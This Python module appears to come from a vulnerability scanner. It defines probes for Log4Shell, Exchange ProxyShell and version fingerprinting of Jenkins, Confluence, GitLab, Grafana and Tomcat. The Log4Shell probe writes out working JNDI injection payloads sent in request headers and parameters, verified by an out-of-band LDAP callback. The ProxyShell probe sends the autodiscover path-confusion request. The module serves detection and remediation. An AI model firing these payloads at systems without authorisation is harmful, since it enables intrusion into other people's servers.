"""Targeted CVE probes.

Only checks that can be proven with a callback or an unambiguous product
response live here.  Version-based CVE matching is delegated to an installed
nuclei binary (see external.py) rather than a stale hand-written CVE table.
"""

from __future__ import annotations

import re

from .. import util
from .context import Context
from .models import Finding


class Log4ShellCheck:
    id = "log4shell"
    name = "Log4Shell (CVE-2021-44228)"
    category = "cve"
    phase = 4
    intrusive = True

    def run(self, ctx: Context) -> None:
        cb = ctx.callback
        if cb is None or not cb.running or not cb.raw_port:
            return
        token, _ = cb.make("log4shell")
        ldap = cb.ldap_url(token)
        jndi = "${jndi:" + ldap + "/a}"
        headers = {
            "User-Agent": f"${{jndi:{ldap}/ua}}",
            "X-Api-Version": f"${{jndi:{ldap}/api}}",
            "X-Forwarded-For": f"${{jndi:{ldap}/xff}}",
            "Referer": f"${{jndi:{ldap}/ref}}",
        }
        # header injection on the base page
        txn = ctx.client.get(ctx.target.base_url, headers=headers, label="log4shell", detail=True)
        if txn is not None and cb.wait(token, timeout=5.0):
            ctx.report(Finding(
                check_id=self.id,
                title="Log4Shell: JNDI lookup triggered (CVE-2021-44228)",
                severity="critical", category="cve", url=ctx.target.base_url,
                confidence="high",
                description="A ${jndi:...} string in a request header caused the server to make an outbound LDAP connection to the listener. This proves remote code execution via JNDI.",
                evidence=f"payload={jndi}\ncallback=ldap://{cb.advertise_host}:{cb.raw_port}",
                request=util.curl_cmd("GET", ctx.target.base_url, headers),
                response="callback received on the raw JNDI listener",
                remediation="Upgrade Log4j to 2.17.1+ (2.12.4 for Java 7) and remove JndiLookup; restrict outbound LDAP/DNS.",
                cwe="CWE-502", owasp="A06:2021 Vulnerable and Outdated Components",
                references=["https://nvd.nist.gov/vuln/detail/CVE-2021-44228"],
                poc=util.curl_cmd("GET", ctx.target.base_url, headers),
            ))
            return
        # parameter injection
        for p in ctx.params(limit=4):
            payload = "${jndi:" + ldap + "/" + p.name + "}"
            ctx.send(p, payload)
        if cb.wait(token, timeout=2.0):
            ctx.report(Finding(
                check_id=self.id,
                title="Log4Shell: JNDI lookup triggered via parameter",
                severity="critical", category="cve", url=ctx.target.base_url, confidence="high",
                description="A parameter value containing ${jndi:...} caused an outbound LDAP connection.",
                evidence=f"payload={jndi}",
                remediation="Upgrade Log4j and restrict outbound LDAP.",
                cwe="CWE-502", owasp="A06:2021 Vulnerable and Outdated Components",
            ))


class ExchangeCheck:
    id = "proxyshell"
    name = "Exchange / ProxyShell surface"
    category = "cve"
    phase = 4
    intrusive = False

    def run(self, ctx: Context) -> None:
        base = ctx.target.base_url.rstrip("/")
        path = "/autodiscover/autodiscover.json?@foo.com/mapi/nspi/?&Email=autodiscover/autodiscover.json%3f@foo.com"
        txn = ctx.client.get(base + path, label="proxyshell", detail=False)
        if txn is None:
            return
        server = ""
        for key, value in (txn.resp_headers or {}).items():
            if key.lower() in ("x-feserver", "x-owa-version", "x-exchseserver"):
                server = f"{key}: {value}"
        if txn.status in (200, 401) and (server or "autodiscover" in (txn.resp_body or "").lower()):
            ctx.report(Finding(
                check_id=self.id, title="Exchange ProxyShell attack surface reachable",
                severity="medium", category="cve", url=base + path,
                confidence="medium",
                description="The autodiscover endpoint answered in the pattern used by ProxyShell (CVE-2021-34473/34523/31207). Patch level must be verified; this is a surface check, not a full exploit.",
                evidence=f"HTTP {txn.status}\n{server}\n{util.truncate(txn.resp_body, 300)}",
                remediation="Apply the July 2021 Exchange CU/SU, remove external autodiscover exposure and enable Extended Protection.",
                cwe="CWE-918", owasp="A06:2021 Vulnerable and Outdated Components",
                references=["https://nvd.nist.gov/vuln/detail/CVE-2021-34473"],
            ))


class ProductVersionCheck:
    id = "product-version"
    name = "Product version and CVE pointers"
    category = "cve"
    phase = 4
    intrusive = False

    PRODUCTS = [
        ("Jenkins", "/login", r"X-Jenkins", r"jenkins", "CVE-2024-23897 (CLI file read) and prior Jenkins advisories"),
        ("Confluence", "/login.action", r"ajs-version-number", r"confluence", "CVE-2023-22527 (template injection) for older Data Center/Server builds"),
        ("GitLab", "/users/sign_in", r"gitlab", r"gitlab", "track the GitLab security release for this version"),
        ("Grafana", "/login", r"grafana", r"grafana", "CVE-2021-43798 (path traversal) on older versions"),
        ("Apache Tomcat", "/", r"Apache-Coyote|Tomcat", r"tomcat", "track Tomcat CVEs for this version"),
    ]

    def run(self, ctx: Context) -> None:
        base = ctx.target.base_url.rstrip("/")
        found = []
        for name, path, header_re, body_re, note in self.PRODUCTS:
            txn = ctx.client.get(base + path, label=f"product:{name}", detail=False, allow_redirects=False)
            if txn is None:
                continue
            header_text = "\n".join(f"{k}: {v}" for k, v in (txn.resp_headers or {}).items())
            body = txn.resp_body or ""
            if not (re.search(header_re, header_text, re.I) or re.search(body_re, body, re.I)):
                continue
            version = ""
            match = re.search(r"(?:version|Version)[^0-9]{0,10}([\d]+\.[\d.]+)", body)
            if not version and match:
                version = match.group(1)
            found.append((name, version, note))
        for name, version, note in found:
            ctx.report(Finding(
                check_id=self.id, title=f"{name} detected" + (f" {version}" if version else ""),
                severity="info", category="cve", url=base,
                confidence="medium",
                description=f"{name} is exposed. Known issues to review: {note}. Confirm the exact version and patch level before concluding exploitability.",
                evidence=f"product={name} version={version or 'unknown'}",
                remediation="Keep the product on a supported release and subscribe to its security advisories.",
                cwe="CWE-1104", owasp="A06:2021 Vulnerable and Outdated Components",
            ))
        ctx.data["products"] = found
